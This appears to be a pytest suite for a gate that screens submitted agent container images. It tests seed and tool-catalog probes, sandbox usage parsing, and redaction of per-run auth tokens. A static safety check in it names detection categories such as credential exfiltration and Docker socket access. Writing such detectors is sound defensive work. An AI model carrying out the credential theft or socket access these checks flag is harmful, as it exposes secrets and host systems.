    async def unexpected_restart(*_: Any, **__: Any) -> gate_module._StageResult:
        raise AssertionError("a usable primary result must not trigger compatibility")

    gate._run_private_challenge = challenge  # type: ignore[method-assign]
    gate._restart_harness_for_compatibility = unexpected_restart  # type: ignore[method-assign]
    primary = gate_module._AuditRuntime(
        harness_base="http://harness:8080",
        gateway_response_token="nonce",
        oracle_answer="answer",
        gateway_state_file=str(state),
    )

    observation, runtime = await gate._run_private_challenge_with_compatibility(
        "v8-behavioral-oracle",
        {"case_id": "c"},
        5,
        audit_runtime=primary,
        tag="sha256:" + "34" * 32,
        container="harness",
        gateway_container="gateway",
        network="network",
        gateway_state_dir=str(tmp_path),
    )
    await gate._client.aclose()

    assert observation.ok
    assert runtime.provider == "platform"


def test_with_tool_endpoint_fills_only_tool_declaring_requests() -> None:
    from ditto_screener.fake_gateway import tool_capability
    from ditto_screener.gate import _with_tool_endpoint

    route = "aBc123_-aBc123_-aBc123_-"
    key = bytes(range(32))

    # The request has the scorer's route, case/user binding, and capability.
    filled = _with_tool_endpoint(
        {"case_id": "c0123456789abcdef", "tools": [{"name": "search_web"}]},
        tool_route=route,
        tool_key=key,
    )
    endpoint = urlsplit(filled["tool_endpoint"])
    assert endpoint.netloc == "host.docker.internal:11436"
    assert endpoint.path == f"/v1/tools/{route}/tool"
    query = parse_qs(endpoint.query)
    assert query == {
        "cap": [tool_capability(key, "c0123456789abcdef", filled["user_id"])],
        "case_id": ["c0123456789abcdef"],
        "user_id": [filled["user_id"]],
    }
    assert len(filled["user_id"]) == 32

    # No tools: unchanged (no endpoint injected).
    assert "tool_endpoint" not in _with_tool_endpoint(
        {"case_id": "c"}, tool_route=route, tool_key=key
    )

    # Explicit endpoint is preserved, not overwritten.
    kept = _with_tool_endpoint(
        {
            "case_id": "c",
            "tools": [{"name": "x"}],
            "tool_endpoint": "http://elsewhere/tool",
        },
        tool_route=route,
        tool_key=key,
    )
    assert kept["tool_endpoint"] == "http://elsewhere/tool"

    # The input mapping is copied, never mutated.
    original = {"case_id": "c", "tools": [{"name": "x"}]}
    _with_tool_endpoint(original, tool_route=route, tool_key=key)
    assert "tool_endpoint" not in original


_USAGE_SAMPLE = (
    "__memory_peak__\n412000000\n__tmpfs__\ntmpfs 524288 12345 511943 3% /tmp\n"
)


def _usage_run(
    calls: list[list[str]], *, sample: str = _USAGE_SAMPLE, exit_code: int = 0
) -> Callable[..., Any]:
    """`_ok_run` that answers the cgroup sample the usage probe reads."""
    ok = _ok_run(calls)

    async def run(
        args: list[str], *, stdin: Any = None, **kwargs: Any
    ) -> tuple[int, str]:
        if args[0] == "exec" and "/bin/sh" in args:
            return exit_code, sample
        return await ok(args, stdin=stdin, **kwargs)

    return run


def _seed_ack_run(calls: list[list[str]], *, body: str) -> Callable[..., Any]:
    """`_ok_run` whose harness answers `/seed` with `body` and HTTP 2xx."""
    ok = _ok_run(calls)

    async def run(
        args: list[str], *, stdin: Any = None, **kwargs: Any
    ) -> tuple[int, str]:
        if args[0] == "exec" and any("/seed" in arg for arg in args):
            return 0, body
        return await ok(args, stdin=stdin, **kwargs)

    return run


def _seed_probe_run(
    calls: list[list[str]],
    *,
    exit_code: int,
    output: str,
    oom: bool = False,
    status: str = "running",
) -> Callable[..., Any]:
    """`_ok_run` whose sidecar `/seed` request fails the way a real one would."""
    ok = _ok_run(calls)

    async def run(
        args: list[str], *, stdin: Any = None, **kwargs: Any
    ) -> tuple[int, str]:
        if args[0] == "exec" and any("/seed" in arg for arg in args):
            return exit_code, output
        if args[:3] == ["container", "inspect", "--format"]:
            return 0, f"{status} {'true' if oom else 'false'}\n"
        return await ok(args, stdin=stdin, **kwargs)

    return run


async def test_seed_probe_runs_after_health_and_costs_no_provider_call(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []
    gate = _gate_with(make_config(), _ok_run(calls), tarball=tarball)
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())

    assert result.outcome == ScreeningOutcome.PASS
    seed_calls = [call for call in calls if any("/seed" in arg for arg in call)]
    assert len(seed_calls) == 1
    assert seed_calls[0][0] == "exec"
    assert "http://harness:8080/seed" in seed_calls[0]
    # The probe is a POST carrying one pair, and it never leaves the isolated
    # network: it is issued from the gateway sidecar, like every other probe.
    assert "POST" in seed_calls[0]


async def test_seed_probe_off_issues_no_request(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []
    gate = _gate_with(
        make_config(seed_probe_mode="off"), _ok_run(calls), tarball=tarball
    )
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())

    assert result.outcome == ScreeningOutcome.PASS
    assert not any("/seed" in arg for call in calls for arg in call)


async def test_seed_probe_shadow_records_failure_without_changing_outcome(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []
    gate = _gate_with(
        make_config(),
        _seed_probe_run(
            calls,
            exit_code=22,
            output='HTTP 500: {"error":"Read-only file system (os error 30)"}',
        ),
        tarball=tarball,
    )
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())

    assert result.outcome == ScreeningOutcome.PASS
    codes = [item.code for item in result.evidence]
    assert "seed-readonly-write" in codes
    summary = next(
        item.summary for item in result.evidence if item.code == "seed-readonly-write"
    )
    assert "/tmp" in summary


async def test_seed_probe_enforce_rejects_with_an_actionable_reason(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []
    gate = _gate_with(
        make_config(seed_probe_mode="enforce"),
        _seed_probe_run(
            calls,
            exit_code=22,
            output='HTTP 500: {"error":"Read-only file system (os error 30)"}',
        ),
        tarball=tarball,
    )
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())

    assert result.outcome == ScreeningOutcome.DETERMINISTIC_REJECT
    assert "/tmp" in result.detail
    assert any(item.code == "seed-readonly-write" for item in result.evidence)


async def test_seed_probe_reports_the_memory_cap_when_the_container_is_oom_killed(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []
    gate = _gate_with(
        make_config(seed_probe_mode="enforce"),
        _seed_probe_run(
            calls,
            exit_code=24,
            output="transport request failed",
            oom=True,
            status="exited",
        ),
        tarball=tarball,
    )
    async with gate._client:
        result = await gate.screen(
            agent_id=_AGENT,
            attempt_id=_ATTEMPT,
            bench_version=12,
            miner_hotkey=_MINER,
            sha256=hashlib.sha256(tarball).hexdigest(),
            download_url=_URL,
            sandbox_memory_limit_mib=6144,
        )

    assert result.outcome == ScreeningOutcome.DETERMINISTIC_REJECT
    # The probe ran at the live cap Platform stamped, and the rejection names
    # that cap rather than claiming a parity it does not have.
    harness = next(
        call
        for call in calls
        if "--network-alias" in call
        and call[call.index("--network-alias") + 1] == "harness"
    )
    assert harness[harness.index("--memory") + 1] == "6144m"
    assert "6144 MiB sandbox memory cap" in result.detail
    assert any(item.code == "seed-memory-cap" for item in result.evidence)


async def test_seed_probe_reports_a_harness_exit_before_any_response(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []
    gate = _gate_with(
        make_config(seed_probe_mode="enforce"),
        _seed_probe_run(
            calls,
            exit_code=24,
            output="transport request failed",
            status="dead",
        ),
        tarball=tarball,
    )
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())

    assert result.outcome == ScreeningOutcome.DETERMINISTIC_REJECT
    assert any(item.code == "seed-exit" for item in result.evidence)


async def test_envelope_usage_is_recorded_for_a_passing_image(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []
    gate = _gate_with(make_config(), _usage_run(calls), tarball=tarball)
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())

    assert result.outcome == ScreeningOutcome.PASS
    usage = next(i for i in result.evidence if i.code == "seed-envelope-usage")
    # A passing image is exactly the case rejections cannot answer: how much of
    # the envelope the fleet actually uses.
    assert "393 MiB" in usage.summary
    assert "2048 MiB" in usage.summary
    assert "12 MiB" in usage.summary


async def test_envelope_usage_is_skipped_when_the_image_has_no_shell(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []
    gate = _gate_with(
        make_config(),
        _usage_run(calls, sample="exec failed: no /bin/sh", exit_code=126),
        tarball=tarball,
    )
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())

    assert result.outcome == ScreeningOutcome.PASS
    assert not any(i.code == "seed-envelope-usage" for i in result.evidence)


def test_sandbox_usage_parses_the_cgroup_sample() -> None:
    usage = gate_module._parse_sandbox_usage(_USAGE_SAMPLE)

    assert usage.memory_peak_bytes == 412000000
    assert usage.tmpfs_used_bytes == 12345 * 1024
    assert usage.tmpfs_capacity_bytes == 524288 * 1024
    assert usage.known


def test_sandbox_usage_is_unknown_on_an_unreadable_sample() -> None:
    usage = gate_module._parse_sandbox_usage("cat: can't open: No such file")

    assert not usage.known
    assert usage.summary("3g", "512m") == ""


@pytest.mark.parametrize(
    "body,reason",
    [
        ("", "no body"),
        ("not json", "not JSON"),
        ("[]", "not a JSON object"),
        ('{"subjects": 0, "links": 0}', "omitted"),
        ('{"pairs": "1"}', "non-integer"),
        ('{"pairs": 0, "subjects": 0, "links": 0}', "0 loaded pairs"),
    ],
)
async def test_seed_probe_rejects_an_acknowledgement_that_loaded_nothing(
    make_config: Callable[..., ScreenerConfig], body: str, reason: str
) -> None:
    # A 2xx alone proves the route exists, not that the wave was ingested.
    tarball = _valid_tar()
    calls: list[list[str]] = []
    gate = _gate_with(
        make_config(seed_probe_mode="enforce"),
        _seed_ack_run(calls, body=body),
        tarball=tarball,
    )
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())

    assert result.outcome == ScreeningOutcome.DETERMINISTIC_REJECT
    assert any(item.code == "seed-ack-invalid" for item in result.evidence)
    assert reason in result.detail


async def test_seed_probe_accepts_the_contract_acknowledgement(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []
    gate = _gate_with(
        make_config(seed_probe_mode="enforce"),
        _seed_ack_run(calls, body='{"pairs": 1, "subjects": 0, "links": 0}'),
        tarball=tarball,
    )
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())

    assert result.outcome == ScreeningOutcome.PASS
    assert not any(i.code == "seed-ack-invalid" for i in result.evidence)


def test_seed_evidence_never_exceeds_the_decision_bound() -> None:
    # A saturated decision plus a failure class plus an envelope sample would
    # otherwise build 17 records and raise before any verdict is submitted.
    saturated = ScreeningDecision(
        outcome=ScreeningOutcome.PASS,
        detail="",
        manifest_digest=CORE_ONLY_MANIFEST.digest,
        reason_code="health-ok",
        evidence=tuple(
            PolicyEvidence("stable-core", f"filler-{index}", "x") for index in range(16)
        ),
    )
    probe = gate_module._SeedProbe(
        False,
        "seed-memory-cap",
        "the harness exceeded the sandbox memory cap",
        usage=gate_module._SandboxUsage(412_000_000, 12_345, 536_870_912),
    )

    result = gate_module._with_seed_probe_evidence(saturated, probe)

    assert len(result.evidence) == 16
    codes = [item.code for item in result.evidence]
    assert codes[-2:] == ["seed-memory-cap", "seed-envelope-usage"]
    assert result.reason_code == "health-ok"


def test_both_probes_keep_their_records_on_a_saturated_decision() -> None:
    # Capping per probe let the seed records evict the catalog records that
    # were appended just before them, losing the shadow measurement.
    saturated = ScreeningDecision(
        outcome=ScreeningOutcome.PASS,
        detail="",
        manifest_digest=CORE_ONLY_MANIFEST.digest,
        reason_code="health-ok",
        evidence=tuple(
            PolicyEvidence("stable-core", f"filler-{index}", "x") for index in range(16)
        ),
    )
    seed = gate_module._SeedProbe(
        False,
        "seed-memory-cap",
        "the harness exceeded the sandbox memory cap",
        usage=gate_module._SandboxUsage(412_000_000, 12_345, 536_870_912),
    )
    catalog = tool_catalog_probe.ProbeVerdict(
        False,
        tool_catalog_probe.CONTEXT_OVERFLOW_CODE,
        "the harness forwarded 2000 tool definitions",
        "highest-floor request has 2000 tools",
    )

    result = gate_module._with_probe_evidence(
        saturated,
        [
            *gate_module._tool_catalog_probe_records(catalog),
            *gate_module._seed_probe_records(seed),
        ],
    )

    assert len(result.evidence) == 16
    assert [item.code for item in result.evidence[-4:]] == [
        tool_catalog_probe.CONTEXT_OVERFLOW_CODE,
        tool_catalog_probe.OBSERVATION_CODE,
        "seed-memory-cap",
        "seed-envelope-usage",
    ]
    assert result.outcome == ScreeningOutcome.PASS
    assert result.reason_code == "health-ok"


def _catalog_probe_run(
    calls: list[list[str]], *, forward: int | None, run_exit: int = 0
) -> Callable[..., Any]:
    """`_ok_run` whose harness forwards ``forward`` of the offered tools.

    It reads the staged ``/run`` body from the gateway state directory and
    appends what the real sidecar gateway would measure for the chat request
    the harness makes. ``forward=None`` forwards the whole catalog.
    """
    ok = _ok_run(calls)
    state: dict[str, Path] = {}

    async def run(
        args: list[str], *, stdin: Any = None, **kwargs: Any
    ) -> tuple[int, str]:
        if args[0] == "run":
            for index, arg in enumerate(args[:-1]):
                if arg == "-v" and args[index + 1].endswith(":/state"):
                    state["dir"] = Path(args[index + 1].rsplit(":", 1)[0])
        if args[0] == "exec" and "http://harness:8080/run" in args:
            calls.append(args)
            staged = args[args.index("http://harness:8080/run") + 2]
            assert staged == "@/state/tool-catalog-run.json"
            request = json.loads((state["dir"] / "tool-catalog-run.json").read_bytes())
            tools = request["tools"] if forward is None else request["tools"][:forward]
            body = json.dumps(
                {
                    "model": "openai/gpt-oss-20b",
                    "messages": [
                        {"role": "system", "content": request["system_prompt"]},
                        {"role": "user", "content": request["user_input"]},
                    ],
                    "tools": [{"type": "function", "function": t} for t in tools],
                }
            ).encode()
            with (state["dir"] / "model-requests").open("ab") as log:
                log.write(json.dumps(measure_model_request(body)).encode() + b"\n")
            if run_exit:
                return run_exit, "HTTP 500: boom"
            return 0, '{"answer": "ok", "tool_calls": []}'
        return await ok(args, stdin=stdin, **kwargs)

    return run


async def _screen_v18(gate: BuildGate, tarball: bytes):  # type: ignore[no-untyped-def]
    async with gate._client:
        return await gate.screen(
            agent_id=_AGENT,
            attempt_id=_ATTEMPT,
            bench_version=18,
            miner_hotkey=_MINER,
            sha256=hashlib.sha256(tarball).hexdigest(),
            download_url=_URL,
        )


def _catalog_runs(calls: list[list[str]]) -> list[list[str]]:
    return [call for call in calls if "http://harness:8080/run" in call]


async def test_tool_catalog_probe_passes_a_harness_that_selects_tools(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []
    gate = _gate_with(
        make_config(tool_catalog_probe_mode="enforce"),
        _catalog_probe_run(calls, forward=8),
        tarball=tarball,
    )
    result = await _screen_v18(gate, tarball)

    assert result.outcome == ScreeningOutcome.PASS
    assert len(_catalog_runs(calls)) == 1
    # The ~1 MiB body travels as a staged file, never as a process argument
    # (Linux caps one argument at 128 KiB).
    assert all(len(arg) < 128 * 1024 for arg in _catalog_runs(calls)[0])
    codes = [item.code for item in result.evidence]
    assert "tool-catalog-context-overflow" not in codes
    size = next(i for i in result.evidence if i.code == "tool-catalog-request-size")
    assert "8 tools" in size.summary
    assert "Groq" not in size.summary


async def test_tool_catalog_probe_enforce_rejects_a_context_overflow(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []
    gate = _gate_with(
        make_config(tool_catalog_probe_mode="enforce"),
        _catalog_probe_run(calls, forward=None),
        tarball=tarball,
    )
    result = await _screen_v18(gate, tarball)

    assert result.outcome == ScreeningOutcome.DETERMINISTIC_REJECT
    assert result.reason_code == "tool-catalog-context-overflow"
    assert "131072-token context window" in result.detail
    assert "2000 tool definitions" in result.detail
    assert (
        reason_code_class("tool-catalog-context-overflow")
        == ReasonCodeClass.AGENT_FAULT
    )


async def test_tool_catalog_probe_shadow_records_an_overflow_without_failing(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []
    gate = _gate_with(
        make_config(),  # shadow is the default
        _catalog_probe_run(calls, forward=None),
        tarball=tarball,
    )
    result = await _screen_v18(gate, tarball)

    assert result.outcome == ScreeningOutcome.PASS
    assert result.reason_code != "tool-catalog-context-overflow"
    codes = [item.code for item in result.evidence]
    assert "tool-catalog-context-overflow" in codes
    size = next(i for i in result.evidence if i.code == "tool-catalog-request-size")
    assert "2000 tools" in size.summary and "Groq" in size.summary


async def test_tool_catalog_probe_passes_when_the_run_fails(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    # A failed /run says nothing certain about the request size. The probe
    # still judges only what the gateway measured.
    tarball = _valid_tar()
    calls: list[list[str]] = []
    gate = _gate_with(
        make_config(tool_catalog_probe_mode="enforce"),
        _catalog_probe_run(calls, forward=0, run_exit=22),
        tarball=tarball,
    )
    result = await _screen_v18(gate, tarball)

    assert result.outcome == ScreeningOutcome.PASS
    size = next(i for i in result.evidence if i.code == "tool-catalog-request-size")
    assert "/run failed" in size.summary


@pytest.mark.parametrize(
    ("mode", "bench_version"), [("off", 18), ("enforce", 17), ("shadow", 12)]
)
async def test_tool_catalog_probe_skips_when_off_or_before_v18(
    make_config: Callable[..., ScreenerConfig], mode: str, bench_version: int
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []
    gate = _gate_with(
        make_config(tool_catalog_probe_mode=mode),
        _catalog_probe_run(calls, forward=None),
        tarball=tarball,
    )
    async with gate._client:
        result = await gate.screen(
            agent_id=_AGENT,
            attempt_id=_ATTEMPT,
            bench_version=bench_version,
            miner_hotkey=_MINER,
            sha256=hashlib.sha256(tarball).hexdigest(),
            download_url=_URL,
        )

    assert result.outcome == ScreeningOutcome.PASS
    assert not _catalog_runs(calls)
    assert not any(i.code.startswith("tool-catalog-") for i in result.evidence)


def test_screening_locks_the_same_persistence_paths_as_scoring() -> None:
    # The scorer pins DITTOBENCH_DB and DITTOBENCH_MEMORY_PATH into the miner
    # sandbox. Screening runs the same envelope, so a harness honouring either
    # variable has to land in the same tmpfs here, or an image can pass one
    # runtime and fail the other for a reason neither reports.
    env = _gateway_runtime_env(
        provider="platform",
        chat_gateway="http://gateway:11435",
        embed_gateway="http://gateway:11434",
    )

    assert env["DITTOBENCH_DB"] == "/tmp/dittobench.db"
    assert env["DITTOBENCH_MEMORY_PATH"] == "/tmp/dittobench-memory.json"


async def test_the_locked_persistence_paths_reach_the_smoke_container(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []
    gate = _gate_with(make_config(), _ok_run(calls), tarball=tarball)
    async with gate._client:
        await _screen(gate, hashlib.sha256(tarball).hexdigest())

    run_call = next(
        call
        for call in calls
        if call[0] == "run" and any(a.startswith("DITTOBENCH_DB=") for a in call)
    )
    assert "DITTOBENCH_MEMORY_PATH=/tmp/dittobench-memory.json" in run_call
    assert "DITTOBENCH_DB=/tmp/dittobench.db" in run_call


def test_gate_threads_l2_turn_timeout_to_the_reviewer(make_config) -> None:  # type: ignore[no-untyped-def]
    derived = _gate_with(make_config(), _ok_run(), tarball=_valid_tar())
    # conftest keeps the 2.4k profile, so the derived cap stays at its floor.
    assert derived._source_reviewer._l2._max_completion_request_seconds == 45.0
    derived = _gate_with(
        make_config(l2_max_completion_tokens=16_000, l2_max_output_tokens=1_000_000),
        _ok_run(),
        tarball=_valid_tar(),
    )
    assert derived._source_reviewer._l2._max_completion_request_seconds == (
        pytest.approx(16_000 / 60)
    )
    explicit = _gate_with(
        make_config(l2_max_completion_request_seconds=300.0),
        _ok_run(),
        tarball=_valid_tar(),
    )
    assert explicit._source_reviewer._l2._max_completion_request_seconds == 300.0


def test_gate_retries_a_relayed_provider_body_fault_once(make_config) -> None:  # type: ignore[no-untyped-def]
    # 2026-10-02/03: four L3 adjudications lost every completed turn to one
    # relayed provider fault and parked as l3-adjudicator-model-provider-fault.
    gate = _gate_with(make_config(), _ok_run(), tarball=_valid_tar())
    assert gate._source_reviewer._l2._retry_provider_body_fault_once is True


def test_static_reject_detail_keeps_its_brackets_when_bounded() -> None:
    """Long paths drop whole trailing locations, never the closing brackets."""
    from ditto_screener.gate import static_malicious_source_detail
    from ditto_screener.policy import SourceReviewObservation

    evidence = [
        {"path": f"{'deep/' * 30}file_{index}.py", "line": index + 1, "category": "c"}
        for index in range(16)
    ]
    observation = SourceReviewObservation(
        ok=True,
        risk_level="high",
        finding_digest="ab" * 32,
        categories=("credential_exfiltration",),
        finding={"evidence": evidence},
    )
    detail = static_malicious_source_detail(observation)

    assert len(detail) <= 1000
    assert detail.startswith(
        "static safety check matched categories=[credential_exfiltration] locations=["
    )
    assert "]; remove or make the flagged code unreachable and resubmit" in detail
    assert "file_0.py:1" in detail


def test_static_reject_detail_omits_paths_with_list_delimiters() -> None:
    from ditto_screener.gate import static_malicious_source_detail
    from ditto_screener.policy import SourceReviewObservation

    observation = SourceReviewObservation(
        ok=True,
        risk_level="high",
        finding_digest="ab" * 32,
        categories=("docker_socket",),
        finding={
            "evidence": [
                {"path": "a,b.py", "line": 1, "category": "c"},
                {"path": "x]y.py", "line": 2, "category": "c"},
                {"path": "ok.py", "line": 3, "category": "c"},
            ]
        },
    )
    detail = static_malicious_source_detail(observation)
    assert "locations=[ok.py:3]" in detail
    assert "a,b.py" not in detail


@pytest.mark.asyncio
async def test_gate_injects_sends_redacts_and_clears_per_run_auth_token(
    make_config,  # type: ignore[no-untyped-def]
) -> None:
    calls: list[list[str]] = []
    secret = "screener-per-run-token-abcdef0123456789"

    async def fake_run(args: list[str], **_kwargs: object) -> tuple[int, str]:
        calls.append(list(args))
        if args and args[0] == "logs":
            return 0, f"leaked DITTOBENCH_ORACLE_AUTH_TOKEN={secret}"
        return 0, '{"status":"ok"}'

    cfg = make_config(
        smoke_env=(("DITTOBENCH_ORACLE_AUTH_TOKEN", "caller-override"),),
    )
    gate = _gate_with(cfg, fake_run, tarball=_valid_tar())
    gate._sidecar_auth_tokens["gw-1"] = secret

    result = await gate._start_harness(
        "img:test",
        "harness-1",
        gateway_container="gw-1",
        network="net-1",
        gateway_state_dir="/tmp/state",
        provider="platform",
        timeout=5.0,
    )
    assert result.passed

    run_cmd = next(c for c in calls if c and c[0] == "run")
    assert f"DITTOBENCH_ORACLE_AUTH_TOKEN={secret}" in run_cmd
    assert "DITTOBENCH_ORACLE_AUTH_TOKEN=caller-override" not in run_cmd

    exec_cmd = next(c for c in calls if c and c[0] == "exec")
    assert f"HARNESS_AUTH_TOKEN={secret}" in exec_cmd

    redacted = await gate._with_container_logs(
        f"probe failed echoing {secret}",
        harness_container="harness-1",
        gateway_container="gw-1",
    )
    assert secret not in redacted
    assert redacted.count("<redacted>") >= 2

    # Also verify detail redaction when Docker logs are empty (early return path).
    async def empty_logs(args: list[str], **_kwargs: object) -> tuple[int, str]:
        if args and args[0] == "logs":
            return 0, ""
        return 0, f"HTTP 401: {secret}"

    empty_gate = _gate_with(cfg, empty_logs, tarball=_valid_tar())
    empty_gate._sidecar_auth_tokens["gw-1"] = secret
    redacted_empty = await empty_gate._with_container_logs(
        f"detail echoing {secret}",
        harness_container="harness-1",
        gateway_container="gw-1",
    )
    assert secret not in redacted_empty
    assert "<redacted>" in redacted_empty

    _code, sidecar_out = await empty_gate._request_from_sidecar(
        "gw-1",
        "http://dittobench-harness:8080/run",
        payload={"case_id": "c1"},
        timeout=5.0,
    )
    assert secret not in sidecar_out
    assert "<redacted>" in sidecar_out

    await gate._teardown(
        "harness-1",
        "img:test",
        gateway_container="gw-1",
        network="net-1",
    )
    assert "gw-1" not in gate._sidecar_auth_tokens
